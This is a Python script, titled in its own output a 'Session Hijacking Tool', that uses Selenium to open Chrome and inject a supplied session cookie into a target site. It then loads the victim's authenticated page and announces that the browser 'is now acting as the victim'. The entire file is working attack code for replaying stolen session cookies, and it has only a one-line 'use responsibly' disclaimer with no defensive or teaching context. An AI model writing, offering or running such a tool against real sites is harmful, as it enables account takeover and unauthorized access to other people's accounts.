#!/usr/bin/env python3
from selenium import webdriver
from selenium.webdriver.chrome.options import Options
from urllib.parse import urlparse
import sys


def validate_url(url):
    """Validate the URL format and ensure it has http/https scheme."""
    try:
        result = urlparse(url)
        if not all([result.scheme, result.netloc]):
            raise ValueError
        if result.scheme not in ('http', 'https'):
            raise ValueError("URL must start with http:// or https://")
        return True
    except ValueError as e:
        print(f"\n[!] Error: {str(e) if str(e) else 'Invalid URL format'}")
        print("[!] Please enter a valid URL including http:// or https://")
        return False
    except Exception as e:
        print(f"\n[!] Unexpected error validating URL: {str(e)}")
        return False


def get_input(prompt, validation_func=None, max_attempts=3):
    """Get user input with optional validation."""
    attempts = 0
    while attempts < max_attempts:
        try:
            user_input = input(prompt).strip()
            if not user_input:
                raise ValueError("Input cannot be empty")

            if validation_func and not validation_func(user_input):
                attempts += 1
                continue

            return user_input
        except ValueError as e:
            print(f"\n[!] Error: {str(e)}")
            attempts += 1
        except KeyboardInterrupt:
            print("\n\n[!] Operation cancelled by user")
            sys.exit(1)
        except Exception as e:
            print(f"\n[!] Unexpected error: {str(e)}")
            attempts += 1

    print("\n[!] Maximum attempts reached. Exiting.")
    sys.exit(1)


def main():
    try:
        print("[*] Session Hijacking Tool - Use responsibly and legally")

        # Get user input with validation
        cookie_name = get_input("Enter the session cookie name (e.g., sessionid): ")
        cookie_value = get_input("Enter the session cookie value: ")
        target_url = get_input(
            "Enter the full target URL (e.g., https://targetsite.com/dashboard): ",
            validation_func=validate_url
        )

        # Parse domain from the target URL safely
        try:
            parsed_url = urlparse(target_url)
            domain = parsed_url.netloc
            if not domain:
                raise ValueError("Could not extract domain from URL")
        except Exception as e:
            print(f"\n[!] Error parsing URL: {str(e)}")
            sys.exit(1)

        # Prepare the session cookie
        session_cookie = {
            "name": cookie_name,
            "value": cookie_value,
            "domain": domain,
            "path": "/"
        }

        # Start Chrome browser with Selenium
        try:
            options = Options()
            options.add_argument("--start-maximized")  # Open window maximized
            driver = webdriver.Chrome(options=options)
        except Exception as e:
            print(f"\n[!] Failed to start browser: {str(e)}")
            print("[!] Make sure you have Chrome and chromedriver installed and in your PATH")
            sys.exit(1)

        print("[*] Launching browser...")

        try:
            # Load the base domain to allow setting cookies
            base_url = f"{parsed_url.scheme}://{domain}"
            driver.get(base_url)

            # Inject the cookie into the browser session
            print("[*] Injecting session cookie...")
            driver.add_cookie(session_cookie)

            # Navigate to the target authenticated page
            print("[*] Navigating to target URL...")
            driver.get(target_url)

            print("[+] Session hijacked. Browser is now acting as the victim.")
            print("[!] Important: Close this browser when done to prevent unauthorized access.")

            # Keep browser open until the user exits
            input("[*] Press Enter to exit and close the browser...")

        except Exception as e:
            print(f"\n[!] Error during browser operations: {str(e)}")
        finally:
            driver.quit()

    except KeyboardInterrupt:
        print("\n\n[!] Operation cancelled by user")
        sys.exit(1)
    except Exception as e:
        print(f"\n[!] Unexpected error: {str(e)}")
        sys.exit(1)


if __name__ == "__main__":
    main()